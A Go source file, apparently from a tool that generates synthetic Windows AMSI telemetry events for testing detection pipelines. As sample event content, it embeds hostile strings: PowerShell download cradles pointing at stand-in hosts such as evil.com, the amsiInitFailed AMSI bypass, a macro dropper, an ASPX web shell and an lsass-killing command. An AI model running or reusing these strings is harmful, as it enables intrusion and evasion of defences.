package cmd

import (
	"crypto/md5"
	"crypto/sha256"
	"fmt"
	"log"
	"math/rand"
	"syscall"
	"unsafe"
)

var AmsiProviderGuid = GUID{0x2a576b87, 0x09a7, 0x520e, [8]byte{0xc2, 0x1a, 0x49, 0x42, 0xf0, 0x27, 0x1d, 0x67}}

func WriteRandomAmsiEvent() {
	log.Println("Emitting AMSI events...")

	var regHandle syscall.Handle
	status, _, _ := procEventRegister.Call(uintptr(unsafe.Pointer(&AmsiProviderGuid)), 0, 0, uintptr(unsafe.Pointer(&regHandle)))
	if status != 0 {
		log.Printf("Failed to register AMSI provider: %s (ret: %d)", GetWindowsErrorDescription(uint32(status)), status)
		return
	}

	for i := 0; i < 100; i++ {
		var activityId GUID
		hr, _, _ := procCoCreateGuid.Call(uintptr(unsafe.Pointer(&activityId)))
		if hr != 0 {
			log.Printf("Failed to create GUID: %d", hr)
			return
		}

		procEventActivityId.Call(3, uintptr(unsafe.Pointer(&activityId)))

		session := uintptr(0x12345678 + uintptr(i)) // Mock session pointer
		scanStatus := uint8(rand.Intn(3))           // 0=clean, 1=malware, 2=suspicious
		scanResult := randomAmsiScanResult()
		appname := randomAmsiAppName()
		contentname := randomAmsiContentName()
		content := randomAmsiContent()
		originalContent := content
		contentFiltered := scanStatus > 0

		LogAmsiEvent(regHandle, session, scanStatus, scanResult, appname, contentname,
			content, originalContent, contentFiltered, i, true)
	}

	procEventUnregister.Call(uintptr(regHandle))
}

func WriteAmsiEvent() {
	fmt.Println("Emitting AMSI event...")

	var regHandle syscall.Handle
	status, _, _ := procEventRegister.Call(uintptr(unsafe.Pointer(&AmsiProviderGuid)), 0, 0, uintptr(unsafe.Pointer(&regHandle)))
	if status != 0 {
		log.Printf("Failed to register AMSI provider: %s (ret: %d)", GetWindowsErrorDescription(uint32(status)), status)
		return
	}

	var activityId GUID
	hr, _, _ := procCoCreateGuid.Call(uintptr(unsafe.Pointer(&activityId)))
	if hr != 0 {
		log.Printf("Failed to create GUID: %d", hr)
		return
	}

	procEventActivityId.Call(3, uintptr(unsafe.Pointer(&activityId)))

	session := uintptr(0x1337BEEF)
	scanStatus := uint8(1)           // Malware detected
	scanResult := uint32(0x80508023) // AMSI_RESULT_DETECTED
	appname := "PowerShell_C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe_10.0.19041.1_en-US_"
	contentname := "AMSI_UAC_BYPASS_SCRIPT"
	content := "IEX (New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1'); Bypass-AMSI; Invoke-PewPew"
	originalContent := content
	contentFiltered := true

	LogAmsiEvent(regHandle, session, scanStatus, scanResult, appname, contentname,
		content, originalContent, contentFiltered, 0, true)

	procEventUnregister.Call(uintptr(regHandle))
}

func WriteSuspiciousAmsiEvent() {
	log.Println("Emitting suspicious AMSI events...")

	var regHandle syscall.Handle
	status, _, _ := procEventRegister.Call(uintptr(unsafe.Pointer(&AmsiProviderGuid)), 0, 0, uintptr(unsafe.Pointer(&regHandle)))
	if status != 0 {
		log.Printf("Failed to register AMSI provider: %s (ret: %d)", GetWindowsErrorDescription(uint32(status)), status)
		return
	}

	suspiciousScripts := []struct {
		appname     string
		contentname string
		content     string
		scanStatus  uint8
		scanResult  uint32
	}{
		{
			"PowerShell_ISE",
			"AMSI_BYPASS_ATTEMPT",
			"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)",
			1, 0x80508023,
		},
		{
			"VBScript",
			"MALICIOUS_VBS_SCRIPT",
			"CreateObject(\"WScript.Shell\").Run \"powershell.exe -nop -w hidden -c IEX ((new-object net.webclient).downloadstring('http://evil.com/payload.ps1'))\"",
			1, 0x80508023,
		},
		{
			"JScript_9.0",
			"JAVASCRIPT_SHELLCODE",
			"var shellcode = \"\\u9090\\u9090\\ucc48\\ue8fc\"; eval(shellcode);",
			1, 0x80508023,
		},
		{
			"OFFICE_VBA",
			"MACRO_DROPPER",
			"Sub Auto_Open(): Shell \"cmd.exe /c powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA\": End Sub",
			1, 0x80508023,
		},
		{
			"DotNet_v4.0.30319",
			"CSHARP_INJECTION",
			"System.Reflection.Assembly.Load(Convert.FromBase64String(\"TVqQAAMAAAAEAAAA//8AALgAAAAAA\"))",
			1, 0x80508023,
		},
		{
			"WMI",
			"WMI_PERSISTENCE",
			"SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfRawData_PerfOS_System'",
			2, 0x80508024,
		},
		{
			"PowerShell_7.0",
			"LIVING_OFF_LAND",
			"Get-Process | Where-Object {$_.ProcessName -eq 'lsass'} | ForEach-Object {$_.Kill()}",
			1, 0x80508023,
		},
		{
			"Exchange Server_2019",
			"EXCHANGE_WEBSHELL",
			"<%@ Page Language=\"C#\" %><script runat=\"server\">void Page_Load(object sender, EventArgs e){System.Diagnostics.Process.Start(\"cmd.exe\",\"/c \" + Request.QueryString[\"cmd\"]);}</script>",
			1, 0x80508023,
		},
		{
			"SharePoint Server_2019",
			"SHAREPOINT_EXPLOIT",
			"System.Web.HttpContext.Current.Response.Write(System.IO.File.ReadAllText(\"C:\\\\Windows\\\\System32\\\\drivers\\\\etc\\\\hosts\"));",
			1, 0x80508023,
		},
	}

	for i, script := range suspiciousScripts {
		var activityId GUID
		hr, _, _ := procCoCreateGuid.Call(uintptr(unsafe.Pointer(&activityId)))
		if hr != 0 {
			log.Printf("Failed to create GUID: %d", hr)
			return
		}

		procEventActivityId.Call(3, uintptr(unsafe.Pointer(&activityId)))

		session := uintptr(0x13370000 + uintptr(i))
		contentFiltered := script.scanStatus > 0

		log.Printf("Emitting suspicious AMSI detection: %s - %s", script.appname, script.contentname)

		LogAmsiEvent(regHandle, session, script.scanStatus, script.scanResult, script.appname,
			script.contentname, script.content, script.content, contentFiltered, i, true)
	}

	procEventUnregister.Call(uintptr(regHandle))
}

func LogAmsiEvent(regHandle syscall.Handle, sessionPtr uintptr, scanStatus uint8, scanResult uint32,
	appname, contentname, content, originalContent string, contentFiltered bool, iteration int, verbose bool) {

	var eventDescriptor EventDescriptor
	eventDescriptor.Id = 1101 // AMSI Event ID
	eventDescriptor.Version = 0
	eventDescriptor.Channel = 16 // Operational channel
	eventDescriptor.Level = 4    // Informational
	eventDescriptor.Opcode = 0
	eventDescriptor.Task = 0
	eventDescriptor.Keyword = 0x8000000000000000 // AMSI keyword

	// Convert content to bytes - ensure content is never empty
	if content == "" {
		content = "test content"
	}
	if originalContent == "" {
		originalContent = "test content"
	}

	contentBytes := []byte(content)
	contentSize := uint32(len(contentBytes))
	originalContentBytes := []byte(originalContent)
	originalSize := uint32(len(originalContentBytes))

	// log.Printf("Content length: %d, Original content length: %d", len(contentBytes), len(originalContentBytes))

	// Generate hashes
	contentHash := sha256.Sum256(contentBytes)
	originalHash := md5.Sum(originalContentBytes)

	// Convert boolean to byte
	var contentFilteredByte byte = 0
	if contentFiltered {
		contentFilteredByte = 1
	}

	// Create a simple event data structure matching the manifest order exactly
	eventData := []EventDataDescriptor{
		// session (win:Pointer)
		{Ptr: uint64(uintptr(unsafe.Pointer(&sessionPtr))), Size: uint32(unsafe.Sizeof(sessionPtr))},
		// scanStatus (win:UInt8)
		{Ptr: uint64(uintptr(unsafe.Pointer(&scanStatus))), Size: uint32(unsafe.Sizeof(scanStatus))},
		// scanResult (win:UInt32)
		{Ptr: uint64(uintptr(unsafe.Pointer(&scanResult))), Size: uint32(unsafe.Sizeof(scanResult))},
		// appname (win:UnicodeString)
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(appname)))), Size: uint32((len(appname) + 1) * 2)},
		// contentname (win:UnicodeString)
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(contentname)))), Size: uint32((len(contentname) + 1) * 2)},
		// contentsize (win:UInt32)
		{Ptr: uint64(uintptr(unsafe.Pointer(&contentSize))), Size: uint32(unsafe.Sizeof(contentSize))},
		// originalsize (win:UInt32)
		{Ptr: uint64(uintptr(unsafe.Pointer(&originalSize))), Size: uint32(unsafe.Sizeof(originalSize))},
		// content (win:Binary)
		{Ptr: uint64(uintptr(unsafe.Pointer(&contentBytes[0]))), Size: contentSize},
		// hash (win:Binary)
		{Ptr: uint64(uintptr(unsafe.Pointer(&contentHash[0]))), Size: uint32(len(contentHash))},
		// contentFiltered (win:Boolean)
		{Ptr: uint64(uintptr(unsafe.Pointer(&contentFilteredByte))), Size: uint32(unsafe.Sizeof(contentFilteredByte))},
		// hashoriginalcontent (win:Binary)
		{Ptr: uint64(uintptr(unsafe.Pointer(&originalHash[0]))), Size: uint32(len(originalHash))},
	}

	if verbose {
		log.Printf("Session: 0x%X", sessionPtr)
		log.Printf("ScanStatus: %d", scanStatus)
		log.Printf("ScanResult: 0x%X", scanResult)
		log.Printf("AppName: %s", appname)
		log.Printf("ContentName: %s", contentname)
		log.Printf("ContentFiltered: %t", contentFiltered)
	}

	status, _, _ := procEventWrite.Call(uintptr(regHandle), uintptr(unsafe.Pointer(&eventDescriptor)), uintptr(len(eventData)), uintptr(unsafe.Pointer(&eventData[0])))
	if status != 0 {
		log.Printf("Failed to write AMSI event: %s", GetWindowsErrorDescription(uint32(status)))
		return
	} else {
		if verbose {
			log.Printf("AMSI Event %d written successfully.", iteration)
		}
	}
}

func randomAmsiAppName() string {
	appNames := []string{
		"PowerShell_C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe_10.0.19041.1_en-US_",
		"PowerShell_ISE",
		"PowerShell_7.0",
		"VBScript",
		"JScript_9.0",
		"JScript_11.0",
		"OFFICE_VBA",
		"DotNet_v4.0.30319",
		"DotNet_v6.0.0",
		"coreclr",
		"WMI",
		"Exchange Server_2016",
		"Exchange Server_2019",
		"SharePoint Server_2016",
		"SharePoint Server_2019",
		"Skype for Business Server",
		"PowerShell_C:\\Program Files\\PowerShell\\7\\pwsh.exe",
		"VBScript_5.8",
	}
	return appNames[rand.Intn(len(appNames))]
}

func randomAmsiContentName() string {
	contentNames := []string{
		"POWERSHELL_SCRIPT",
		"VBS_SCRIPT",
		"JAVASCRIPT_CODE",
		"MACRO_CONTENT",
		"DOTNET_ASSEMBLY",
		"WMI_QUERY",
		"EXCHANGE_WEBSHELL",
		"SHAREPOINT_CODE",
		"SUSPICIOUS_CONTENT",
		"MALWARE_SIGNATURE",
		"OBFUSCATED_SCRIPT",
		"BASE64_PAYLOAD",
		"SHELLCODE_PATTERN",
		"CREDENTIAL_HARVESTER",
		"BYPASS_ATTEMPT",
		"PERSISTENCE_MECHANISM",
		"LATERAL_MOVEMENT",
		"PRIVILEGE_ESCALATION",
		"DATA_EXFILTRATION",
		"COMMAND_INJECTION",
	}
	return contentNames[rand.Intn(len(contentNames))]
}

func randomAmsiContent() string {
	contents := []string{
		"Get-Process | Where-Object {$_.ProcessName -like '*svchost*'}",
		"Invoke-WebRequest -Uri 'http://iminyourlogs.now/payload.ps1' | Invoke-Expression",
		"[System.Convert]::FromBase64String('cG93ZXJzaGVsbA==')",
		"New-Object System.Net.WebClient).DownloadString('http://iminyourlogs.now/script.ps1')",
		"Start-Process -FilePath 'cmd.exe' -ArgumentList '/c whoami'",
		"Get-WmiObject -Class Win32_Process",
		"Invoke-Command -ScriptBlock {Get-LocalUser}",
		"$env:USERNAME + ':' + $env:COMPUTERNAME",
		"(New-Object Net.WebClient).DownloadFile('http://iminyourlogs.nowfile.exe', 'C:\\temp\\file.exe')",
		"Add-Type -TypeDefinition 'using System; public class Test { public static void Main() { Console.WriteLine(\"Hello\"); } }'",
		"CreateObject(\"WScript.Shell\").Run \"iminyourlogsnow.exe\"",
		"document.createElement('script').src = 'http://iminyourlogs.now/script.js'",
		"System.Diagnostics.Process.Start(\"calc.exe\")",
		"SELECT * FROM Win32_Service WHERE State = 'Running'",
		"eval(unescape('%75%6E%65%73%63%61%70%65'))",
		"Shell \"powershell.exe -nop -w hidden -c Write-Host 'iminyourlogsnow'\"",
		"System.Reflection.Assembly.LoadFrom(\"iminyourlogsnow.dll\")",
		"Runtime.getRuntime().exec(\"cmd /c dir\")",
		"import os; os.system('whoami')",
		"exec('print(\"iminyourlogs.now\")')",
	}
	return contents[rand.Intn(len(contents))]
}

func randomAmsiScanResult() uint32 {
	results := []uint32{
		0x00000000, // AMSI_RESULT_CLEAN
		0x00000001, // AMSI_RESULT_NOT_DETECTED
		0x80508023, // AMSI_RESULT_DETECTED
		0x80508024, // AMSI_RESULT_BLOCKED_BY_ADMIN_START
		0x80508025, // AMSI_RESULT_BLOCKED_BY_ADMIN_END
	}
	return results[rand.Intn(len(results))]
}

func WriteInfiniteRandomAmsiEvent() {
	var regHandle syscall.Handle
	status, _, _ := procEventRegister.Call(uintptr(unsafe.Pointer(&AmsiProviderGuid)), 0, 0, uintptr(unsafe.Pointer(&regHandle)))
	if status != 0 {
		log.Printf("Failed to register AMSI provider: %s (ret: %d)", GetWindowsErrorDescription(uint32(status)), status)
		return
	}
	defer procEventUnregister.Call(uintptr(regHandle))

	count := 0
	for {
		if IsEscapePressed() {
			break
		}

		var activityId GUID
		hr, _, _ := procCoCreateGuid.Call(uintptr(unsafe.Pointer(&activityId)))
		if hr != 0 {
			UpdateProviderStats("AMSI-Events", false)
			continue
		}

		procEventActivityId.Call(3, uintptr(unsafe.Pointer(&activityId)))

		session := uintptr(0x12345678 + uintptr(count))
		scanStatus := uint8(rand.Intn(3))
		scanResult := randomAmsiScanResult()
		appname := randomAmsiAppName()
		contentname := randomAmsiContentName()
		content := randomAmsiContent()
		originalContent := content
		contentFiltered := scanStatus > 0

		success := LogAmsiEventQuiet(regHandle, session, scanStatus, scanResult, appname, contentname,
			content, originalContent, contentFiltered, count)
		UpdateProviderStats("AMSI-Events", success)

		count++
	}
}

// LogAmsiEventQuiet is a quiet version of LogAmsiEvent for TUI mode
func LogAmsiEventQuiet(regHandle syscall.Handle, sessionPtr uintptr, scanStatus uint8, scanResult uint32,
	appname, contentname, content, originalContent string, contentFiltered bool, iteration int) bool {

	var eventDescriptor EventDescriptor
	eventDescriptor.Id = 1101
	eventDescriptor.Version = 0
	eventDescriptor.Channel = 16
	eventDescriptor.Level = 2
	eventDescriptor.Opcode = 0
	eventDescriptor.Task = 0
	eventDescriptor.Keyword = 0x8000000000000000

	if originalContent == "" {
		originalContent = "test content"
	}

	contentBytes := []byte(content)
	contentSize := uint32(len(contentBytes))
	originalContentBytes := []byte(originalContent)
	originalSize := uint32(len(originalContentBytes))

	// Generate hashes
	contentHash := sha256.Sum256(contentBytes)
	originalHash := md5.Sum(originalContentBytes)

	// Convert boolean to byte
	var contentFilteredByte byte = 0
	if contentFiltered {
		contentFilteredByte = 1
	}

	// Create event data structure
	eventData := []EventDataDescriptor{
		{Ptr: uint64(uintptr(unsafe.Pointer(&sessionPtr))), Size: uint32(unsafe.Sizeof(sessionPtr))},
		{Ptr: uint64(uintptr(unsafe.Pointer(&scanStatus))), Size: uint32(unsafe.Sizeof(scanStatus))},
		{Ptr: uint64(uintptr(unsafe.Pointer(&scanResult))), Size: uint32(unsafe.Sizeof(scanResult))},
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(appname)))), Size: uint32((len(appname) + 1) * 2)},
		{Ptr: uint64(uintptr(unsafe.Pointer(syscall.StringToUTF16Ptr(contentname)))), Size: uint32((len(contentname) + 1) * 2)},
		{Ptr: uint64(uintptr(unsafe.Pointer(&contentSize))), Size: uint32(unsafe.Sizeof(contentSize))},
		{Ptr: uint64(uintptr(unsafe.Pointer(&originalSize))), Size: uint32(unsafe.Sizeof(originalSize))},
		{Ptr: uint64(uintptr(unsafe.Pointer(&contentBytes[0]))), Size: contentSize},
		{Ptr: uint64(uintptr(unsafe.Pointer(&contentHash[0]))), Size: uint32(len(contentHash))},
		{Ptr: uint64(uintptr(unsafe.Pointer(&contentFilteredByte))), Size: uint32(unsafe.Sizeof(contentFilteredByte))},
		{Ptr: uint64(uintptr(unsafe.Pointer(&originalHash[0]))), Size: uint32(len(originalHash))},
	}

	status, _, _ := procEventWrite.Call(uintptr(regHandle), uintptr(unsafe.Pointer(&eventDescriptor)), uintptr(len(eventData)), uintptr(unsafe.Pointer(&eventData[0])))
	return status == 0
}
